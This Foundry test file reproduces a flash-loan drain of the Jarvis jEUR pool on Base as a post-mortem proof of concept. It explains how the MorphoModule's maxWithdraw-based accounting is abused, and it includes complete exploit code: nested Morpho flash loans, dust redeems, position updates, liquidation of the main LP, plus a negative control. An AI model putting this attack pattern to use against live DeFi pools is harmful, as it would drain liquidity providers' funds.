// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import {Test} from "forge-std/Test.sol";

// Jarvis jEUR multi-LP pool collateral-accounting drain PoC (Base, 2026-12-14). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive at the
// attack transaction. Every protocol call is a typed call on the real verified Base contracts in the
// snapshot: the Morpho Blue flash loans, the Jarvis jEUR pool (mint / redeem / liquidate /
// updatePositions), and its MorphoModule over the steakUSDC MetaMorpho vault. The exploit path uses
// no cheats; the only cheat is a deal() of its own working capital in the negative control.
//
// @KeyInfo - Total Lost : ~8.3K USDC of LP collateral (the attacker's profit is 1,000.880589 USDC;
//            the rest moved into the pool's unclaimed DAO commission)
// Attacker : https://basescan.org/address/0xfe2aacc1d25133e2461496b742b64cf9eae4e66f
// Attack Contract : https://basescan.org/address/0xe19db3a88d6faa3cefceecb17a6added23f48855
// Vulnerable Contract : https://basescan.org/address/0x63ec2b83b5090d99f37b535c74bf6124013a0cb3 (MorphoModule)
// Attack Tx : https://basescan.org/tx/0x252e8cae1134bca20a6630ae4c0c6a6e17a8e05aa75e706d12e528d07c349609
//
// @Analysis
// The Jarvis jEUR multi-LP pool keeps its USDC collateral in steakUSDC, a MetaMorpho vault, and its
// MorphoModule books the amount that left the pool on a withdraw as deposited + interest -
// steakUSDC.maxWithdraw(pool). MetaMorpho caps maxWithdraw by the USDC that Morpho Blue holds, so
// while a Morpho flash loan has taken almost all of Morpho Blue's USDC, a 0.01 jEUR redeem books
// thousands of USDC as withdrawn: the pool's collateralDeposited and the LPs' collateral drop with it.
// When the loan is repaid, updatePositions sees the missing USDC as interest and splits it between the
// pool and the DAO commission, so the LPs keep only part of it. The attacker flash-borrows 45,142.91
// USDC from Morpho Blue and mints jEUR with it, then repeats the drain twice (two nested Morpho flash
// loans of ~185.5M USDC, each with a 0.01 jEUR redeem and an updatePositions call afterwards), which
// leaves the main LP under its collateral requirement. It liquidates that LP with its jEUR, redeems
// the rest, and repays the loan. The profit is the net of the attack contract's USDC Transfer logs.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IJarvisPool {
    struct MintParams {
        uint256 minNumTokens;
        uint256 collateralAmount;
        uint256 expiration;
        address recipient;
    }

    struct RedeemParams {
        uint256 numTokens;
        uint256 minCollateral;
        uint256 expiration;
        address recipient;
    }

    function mint(MintParams calldata) external returns (uint256, uint256);
    function redeem(RedeemParams calldata) external returns (uint256, uint256);
    function liquidate(address lp, uint256 numSynthTokens) external returns (uint256);
    function updatePositions() external;
}

contract Jarvis_exp is Test {
    IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    IERC20 constant JEUR = IERC20(0x4154550f4Db74Dc38d1FE98e1F3F28ed6daD627d);
    IMorpho constant MORPHO = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IJarvisPool constant POOL = IJarvisPool(0x67aEFc812Ec0A83A327C05d6E7913C35b48BfB94);
    address constant LP = 0x877935876F1b0Ac524d557d31fD4654233Db4524;

    uint256 constant FORK_BLOCK = 70_454_311; // block that contains the attack tx (index 17)
    uint256 constant EXPIRATION = type(uint160).max;
    uint256 constant LOAN = 45_142_911_422; // USDC, also the mint amount
    uint256 constant DRAIN_1 = 185_477_237_638_029; // USDC, nested flash loan
    uint256 constant DRAIN_2 = 185_475_535_311_774; // USDC, nested flash loan
    uint256 constant REDEEM_DUST = 0.01 ether; // jEUR
    uint256 constant LIQUIDATE_JEUR = 40_004_033_076_735_117_483_323;
    uint256 constant FINAL_REDEEM_JEUR = 1_968_140_152_546_057_540_013;

    bool controlMode;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", FORK_BLOCK);
        vm.label(address(USDC), "USDC");
        vm.label(address(JEUR), "jEUR");
        vm.label(address(MORPHO), "MorphoBlue");
        vm.label(address(POOL), "JarvisPool");
        vm.label(LP, "MainLP");
    }

    function testExploit() public {
        // The default test contract address may already hold USDC on Base, so profit is a difference.
        uint256 usdcBefore = USDC.balanceOf(address(this));

        MORPHO.flashLoan(address(USDC), LOAN, abi.encode(uint8(0)));

        uint256 profit = USDC.balanceOf(address(this)) - usdcBefore;
        emit log_named_decimal_uint("attacker USDC profit", profit, 6);
        assertEq(profit, 1_000_880_589);
    }

    // Negative control: the SAME entry (flash-borrow USDC, mint jEUR with it) but WITHOUT the two
    // nested-flash-loan drains and the updatePositions/liquidate steps. A plain mint-then-redeem round
    // trip only pays the pool's fee and spread, so it cannot profit. This isolates the drain
    // (maxWithdraw booked while Morpho Blue is emptied) as the sole source of the attacker's gain.
    // Cheat-OK: the capital is dealt instead of flash-borrowed because the benign path has nothing to
    // repay a flash loan with.
    function testControl_NoDrainNoProfit() public {
        deal(address(USDC), address(this), LOAN);
        uint256 usdcBefore = USDC.balanceOf(address(this));

        USDC.approve(address(POOL), LOAN);
        (uint256 minted,) = POOL.mint(IJarvisPool.MintParams(0, LOAN, EXPIRATION, address(this)));
        JEUR.approve(address(POOL), minted);
        POOL.redeem(IJarvisPool.RedeemParams(minted, 0, EXPIRATION, address(this)));

        int256 net = int256(USDC.balanceOf(address(this))) - int256(usdcBefore);
        emit log_named_decimal_int("control net USDC (no drain)", net, 6);
        assertLt(net, 0);
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        if (assets == LOAN) {
            // 1. Mint jEUR with the whole loan.
            USDC.approve(address(POOL), LOAN);
            POOL.mint(IJarvisPool.MintParams(0, LOAN, EXPIRATION, address(this)));

            // 2. Twice: drain Morpho Blue's USDC with a nested loan, redeem 0.01 jEUR inside it, then update positions.
            MORPHO.flashLoan(address(USDC), DRAIN_1, abi.encode(uint8(1)));
            POOL.updatePositions();
            MORPHO.flashLoan(address(USDC), DRAIN_2, abi.encode(uint8(1)));
            POOL.updatePositions();

            // 3. The main LP is under its requirement: liquidate it, redeem the rest, repay the loan.
            JEUR.approve(address(POOL), LIQUIDATE_JEUR);
            POOL.liquidate(LP, LIQUIDATE_JEUR);
            JEUR.approve(address(POOL), FINAL_REDEEM_JEUR);
            POOL.redeem(IJarvisPool.RedeemParams(FINAL_REDEEM_JEUR, 0, EXPIRATION, address(this)));
        } else {
            // Morpho Blue is drained: maxWithdraw(pool) is capped, so the dust redeem books most of the deposit as withdrawn.
            JEUR.approve(address(POOL), REDEEM_DUST);
            POOL.redeem(IJarvisPool.RedeemParams(REDEEM_DUST, 0, EXPIRATION, address(this)));
        }
        USDC.approve(address(MORPHO), assets);
    }
}
